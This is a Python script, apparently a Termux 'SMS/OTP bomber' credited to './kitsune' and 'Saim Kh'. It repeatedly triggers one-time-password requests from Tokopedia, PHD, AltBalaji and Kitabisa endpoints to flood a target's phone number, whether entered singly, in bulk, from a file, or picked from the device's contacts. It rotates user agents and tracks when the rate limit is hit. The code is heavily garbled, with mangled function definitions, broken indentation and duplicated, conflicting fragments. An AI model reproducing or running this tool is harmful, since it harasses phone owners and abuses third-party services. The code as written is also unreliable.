#!/usr/bin/python3

# Built-in modules
import os
import sys
import json
import time
import random
import re

# External modules with auto-install (requests)
try:
    import requests
except ImportError:
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install", "requests"])
    import requests


# Safe color codes class
class Colors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    RESET = '\033[0m'


# Logo function (safe & optional color args)
def logo(k='', m='', h='', auth=None):
    """
    Return the ASCII logo string.
    k, m, h : optional color code strings (e.g. Colors.GREEN)
    auth    : optional author string
    """
    # Clear terminal (Termux / Unix)
    try:
        os.system('clear')
    except Exception:
        pass

    if auth is None:
        auth = f"{m}  Author : {k}./kitsune{Colors.RESET}"

    art = f'''
{k}╭━┳━╭━╭━╮{m}╮\\\\\\\\\\\\\\\\\\\\{h}╔═╗╔═╗╔═╗╔╦╗
{k}┃┈┈┈┣▅╋▅┫┃{m}\\\\\\\\\\\\\\\\\\\\{h}╚═╗╠═╝╠═╣║║║
{k}┃┈┃┈╰━╰━━━━━━╮{m}\\\\{h}╚═╝╩  ╩ ╩╩ ╩
{k}╰┳╯┈┈┈┈┈┈┈┈┈◢▉◣{m}\\\\{h}╔═╗╔╦╗╔═╗
{k}╲┃┈┈┈┈┈┈┈┈┈┈▉▉▉{m}\\\\{h}╚═╗║║║╚═╗
{k}╲┃┈┈┈┈┈┈┈┈┈┈◥▉◤{m}\\\\{h}╚═╝╩ ╩╚═╝
{k}╲┃┈┈┈┈╭━┳━━━━╯{m}\\\\{h}╦ ╦╦ ╦╔═╗╔╦╗╔═╗╔═╗╔═╗╔═╗
{k}╲┣━━━━━━┫{m}\\\\\\\\\\\\\\\\{h}║║║╠═╣╠═╣ ║ ╚═╗╠═╣╠═╝╠═╝
{k}╲┃┈┈┈┈┈┈┃{m}\\\\\\\\\\\\\\\\{h}╚╩╝╩ ╩╩ ╩ ╩ ╚═╝╩ ╩╩  ╩
{auth}{h}
'''
    return art


# Bot class with phd and balaji functions
class SpamBot:
    def __init__(self, nomer):
        # Ensure nomer is string
        self.nomer = str(nomer)

def tokped(self):                               rands=random.choice(open('ua.txt').readlines()).split('\n')[0]                          kirim = {                                       'User-Agent' : rands,                       'Accept-Encoding' : 'gzip, deflate',                                                    'Connection' : 'keep-alive',                'Origin' : 'https://accounts.tokopedia.com',                                            'Accept' : 'application/json, text/javascript, */*; q=0.01',                            'X-Requested-With' : 'XMLHttpRequest',                                                  'Content-Type' : 'application/x-www-form-urlencoded; charset=UTF-8'                 }                                           regist = requests.get('https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn='+self.nomer+'&ld=https%3A%2F%2Faccounts.tokopedia.com%2Fregister%3Ftype%3Dphone%26phone%3D{}%26status%3DeyJrIjp0cnVlLCJtIjp0cnVlLCJzIjpmYWxzZSwiYm90IjpmYWxzZSwiZ2MiOmZhbHNlfQ%253D%253D', headers = kirim).text              Token = re.search(r'\<input\ id=\"Token\"\ value=\"(.*?)\"\ type\=\"hidden\"\>',
 regist).group(1)
 formulir = {                                    "otp_type" : "116",                         "msisdn" : self.nomer,                      "tk" : Token,                               "email" : '',                               "original_param" : "",                      "user_id" : "",
            "signature" : "",
            "number_otp_digit" : "6"                }
            req = requests.post('https://accounts.tokopedia.com/otp/c/ajax/request-wa', headers = kirim, data = formulir).text                  if 'Anda sudah melakukan 3 kali pengiriman kode' in req:                                    return f'\x1b[91mSpamm Tokped {self.nomer} \x1b[91mFail!'                           else:
            return f'\x1b[92mSpamm Tokped {s
elf.nomer} {h}Success!'

def apakah():                                   while True:                                     lan=str(input(k+'\tWant more? y/n : '+h))                                               if( lan == 'y' or lan == 'Y'):                  jnspam()
        elif(lan == 'n' or lan == 'N'):                 print(p)                                    break
        else:
            continue
            
            ef files():                                    fil=str(input(k+'\tFile : '+h))             if fil in os.listdir(os.getcwd()):              l=open(fil,'r').readlines()                 js=int(input(k+'\tTotal spam : '+h))        dly=int(input(k+'\tDelay : '+h))            for pp in range(js):                            for d in range(len(l)-1):                       io=l[d].split('\n')[0]                      z=spam(io)                                  if jns == 'ktbs':                               print('\t'+z.spam().__str__())                                                      elif jns == 'tkpd':                             print('\t'+z.tokped().__str__())                                                    elif jns == 'blji':                             print('\t'+z.balaji().__str__())                                                    elif jns == 'smua':                             print('\t'+z.spam().__st
r__())
                    print('\t'+z.tokped().__str__())
                    print('\t'+z.balaji().__str__())                                                        print('\t'+z.phd().__str
__())                                                           print('\t'+z.TokoTalk().__str__())
                elif jns == 'pehd':                             print('\t'+z.phd().__str
__())                                                       elif jns == 'ttk':
                    print('\t'+z.TokoTalk().
__str__())
   else                          
                 print()              
                   time.sleep(dly)          
           apakah()             
                   else:                      
     print(m+f'\tFile {fil} doesn`t exist')

single():                                   nomer=str(input(k+'\tPhone number : '+h))                                               jm=int(input(k+'\tTotal spam : '+h))        dly=int(input(k+'\tDelay : '+h))            for oo in range(jm):                            z=spam(nomer)                               if jns == 'ktbs':                               print('\t'+z.spam().__str__())          elif jns == 'tkpd':                             print('\t'+z.tokped())                  elif jns == 'blji':
            print('\t'+z.balaji())
        elif jns == 'smua':
            print('\t'+z.spam().__str__())
            print('\t'+z.tokped())
            print('\t'+z.balaji())
            print('\t'+z.phd())
            print('\t'+z.TokoTalk())
        elif jns == 'pehd':
            print('\t'+z.phd())
        elif jns == 'ttk':                              print('\t'+z.TokoTalk())
        else:
            print()
        time.sleep(dly)
    apakah()
    
       def multi():
    nomer=[]
    jum=int(input(k+'\tTotal number : '+h))
    for i in range(jum):
        nomer.append(str(input(k+f'\tNumber
-{i+1} : '+h)))
    spm=int(input(k+'\tTotal spam : '+h))       dly=int(input(k+'Delay : '+h))
    kk=len(nomer)
    for i in range(spm):
        for ss in range(kk):
            z=spam(nomer[ss])
            if jns == 'ktbs':
                print('\t'+z.spam().__str__())                                                      elif jns == 'tkpd':                             print('\t'+z.tokped())                  elif jns == 'blji':                             print('\t'+z.balaji())                  elif jns == 'smua':                             print('\t'+z.spam().__str__())                                                          print('\t'+z.tokped())                      print('\t'+z.balaji())                      print('\t'+z.phd())                         print('\t'+z.TokoTalk())
            elif jns == 'pehd':
                print('\t'+z.phd())                     elif jns == 'ttk':                              print('\t'+z.TokoTalk())                else:                                           print()
        time.sleep(dly)
    apakah()



    # PHD function
    def phd(self):
        try:
            param = {'phone_number': self.nomer}
            r = requests.post(
                'https://www.phd.co.id/en/users/sendOTP',
                data=param,
                timeout=10
            )
            if 'We have sent an OTP to your phone, Please enter the 4 digit code.' in r.text:
                return f'{Colors.GREEN}Spamm PHD {self.nomer} Success!{Colors.RESET}'
            else:
                return f'{Colors.RED}Spamm PHD {self.nomer} Fail!{Colors.RESET}'
        except Exception as e:
            return f'{Colors.RED}Error in PHD: {e}{Colors.RESET}'

    # BALAJI function
    def balaji(self):
        try:
            urlb = "https://api.cloud.altbalaji.com/accounts/mobile/verify?domain=ID"
            kod = "62"
            ata = {
                "country_code": kod,
                "phone_number": self.nomer
            }
            head = {
                "Content-Length": f"{len(str(ata))}",
                "Accept": "application/json, text/plain, */*",
                "Origin": "https://lite.altbalaji.com",
                "Save-Data": "on",
                "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; vivo 1718) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.89 Mobile Safari/537.36",
                "Content-Type": "application/json;charset=UTF-8",
                "Referer": "https://lite.altbalaji.com/subscribe?progress=input",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "en-IN,en;q=0.9,en-GB;q=0.8,en-US;q=0.7,hi;q=0.6"
            }

            req = requests.post(urlb, data=json.dumps(ata), headers=head, timeout=10)

            if '{"status":"ok"}' in req.text:
                return f'{Colors.GREEN}Spamm BALAJI {self.nomer} Success!{Colors.RESET}'
            else:
                return f'{Colors.RED}Spamm BALAJI {self.nomer} Fail!{Colors.RESET}'
        except Exception as e:
            return f'{Colors.RED}Error in BALAJI: {e}{Colors.RESET}'


# If run as script, show logo then run examples
if __name__ == "__main__":
    # Example color choices (change as you like)
    k = Colors.GREEN
    m = Colors.YELLOW
    h = Colors.RESET
    author_text = f"{m}  Author : Saim Kh{h}"

    # Print logo
    print(logo(k=k, m=m, h=h, auth=author_text))

    # Example usage of SpamBot
    number = input("Enter phone number (example 03XXXXXXXXX): ").strip() or "1234567890"
    bot = SpamBot(number)

    # Call functions and print their results
    print(bot.phd())
    time.sleep(0.5)
    print(bot.balaji())
    
    def termux():                                   os.system('termux-contact-list > .contact')                                             po=json.loads(open('.contact','r').read())                                              lenpo=len(po)                               for poh in range(lenpo):
        print(m+str(poh+1)+' '+k+po[poh]['name'])
    nj=po[int(input(u+'\tchoose > '+h))-1]['number']
    dly=int(input(u+'\tDelay > '+h))            for w in range(int(input(u+'\tTotal spam
 : '+h))):                                          z=spam(nj)
        if jns == 'ktbs':                               print('\t'+z.spam().__str__())
        elif jns == 'tkpd':
            print('\t'+z.tokped())                  elif jns == 'blji':
            print('\t'+z.balaji())                  elif jns == 'smua':
            print('\t'+z.spam().__str__())
            print('\t'+z.tokped())
            print('\t'+z.balaji())                      print('\t'+z.phd())
            print('\t'+z.TokoTalk())                elif jns == 'pehd':                             print('\t'+z.phd())                     elif jns == 'ttk':
            print('\t'+z.TokoTalk())                time.sleep(dly)                         apakah()
    
    def main():
    # Colors setup (replace your previous variables with this safe version)
    b = Colors.YELLOW
    bm = Colors.GREEN
    m = Colors.YELLOW
    h = Colors.RESET
    u = Colors.RED

    while True:
        # Print logo
        print(logo())

        # Print menu safely
        print(
            f"{b}╔══════════════════════════════\n"
            f"{b}║{h}〘 {m}MODE {h}〙\n"
            f"{b}╠══════════════════════════════{b}\n"
            f"║{m}『{h}▣{m}』{bm} Back\n"
            f"{b}╠══════════════════════════════{b}\n"
            f"║{m}『{h}1{m}』 {bm}Single Number\n"
            f"║{m}『{h}2{m}』 {bm}Multi Number\n"
            f"║{m}『{h}3{m}』 {bm}Load number from file\n"
            f"║{m}『{h}4{m}』 {bm}Select number from contact\n"
            f"{b}╠══════════════════════════════"
        )

        # User input safely
        pil = input(f"{b}╚══{m}〙{u}Mode{m} ▶ {h}").strip()

        # Menu actions
        if pil in ['1', '01']:
            single()
        elif pil in ['2', '02']:
            multi()
        elif pil in ['3', '03']:
            files()
        elif pil in ['4', '04']:
            termux()
        elif pil in ['0', '00']:
            jnspam()
        else:
            print(m + "             Don't leave it blank")
            time.sleep(2)

# Run main safely
if __name__ == "__main__":
    main()
    
    import requests

class Spam:
    def __init__(self, nomer):
        self.nomer = str(nomer)

    def spam(self):
        """
        Send spam OTP to Kitabisa (safe version)
        Returns success/fail string with colors
        """
        GREEN = '\033[92m'
        RED = '\033[91m'
        RESET = '\033[0m'

        try:
            url = f'https://core.ktbs.io/v2/user/registration/otp/{self.nomer}'
            hasil = requests.get(url, timeout=10)

            if hasil.status_code == 200:
                return f'{GREEN}Spamm Kitabisa {self.nomer} Success!{RESET}'
            elif hasil.status_code == 500:
                return f'{RED}Spamm Kitabisa {self.nomer} Fail!{RESET}'
            else:
                return f'{RED}Spamm Kitabisa {self.nomer} Unexpected status {hasil.status_code}{RESET}'
        except Exception as e:
            return f'{RED}Error sending Kitabisa OTP: {e}{RESET}'
            
            
          
     import sys

# Example color-free variables (use if you want colors later)
b = ""
m = ""
h = ""
bm = ""
u = ""

jns = None  # Global variable to store selected spam type

def logo():
    # Simple placeholder logo
    return "=== SPAM BOT ===\n"

def jnspam():
    global jns
    print(logo())

    # Menu
    print(
        f"{b}╔══════════════════════════════\n"
        f"{b}║{h}〘 {m}SPAM {h}〙\n"
        f"{b}╠══════════════════════════════{b}\n"
        f"║{m}『{h}▣{m}』{bm} Exit\n"
        f"{b}╠══════════════════════════════{b}\n"
        f"║{m}『{h}1{m}』 {bm}All\n"
        f"║{m}『{h}2{m}』 {bm}PHD\n"
        f"║{m}『{h}3{m}』 {bm}KitaBisa\n"
        f"║{m}『{h}4{m}』 {bm}Tokopedia\n"
        f"║{m}『{h}5{m}』 {bm}TokoTalk (Unlimited)\n"
        f"║{m}『{h}6{m}』 {bm}Balaji (Without +62 or 0)\n"
        f"{b}╠══════════════════════════════"
    )

    while True:
        oy = input(f"{b}╚══{m}〙{u}Spam{m} ▶ {h}").strip()

        if oy in ['1', '01']:
            jns = 'smua'
            break
        elif oy in ['2', '02']:
            jns = 'pehd'
            break
        elif oy in ['3', '03']:
            jns = 'ktbs'
            break
        elif oy in ['4', '04']:
            jns = 'tkpd'
            break
        elif oy in ['5', '05']:
            jns = 'ttk'
            break
        elif oy in ['6', '06']:
            jns = 'blji'
            break
        elif oy in ['0', '00']:
            sys.exit()
        else:
            print("Don't leave it blank!")
            continue

    # Call main menu or spam execution function
    main()

# --------------------------
# Placeholder main function
# --------------------------
def main():
    print("Main menu called. Selected spam type:", jns)

# Run script
if __name__ == "__main__":
    jnspam()     
          
          
          
          
          
          
          
            
          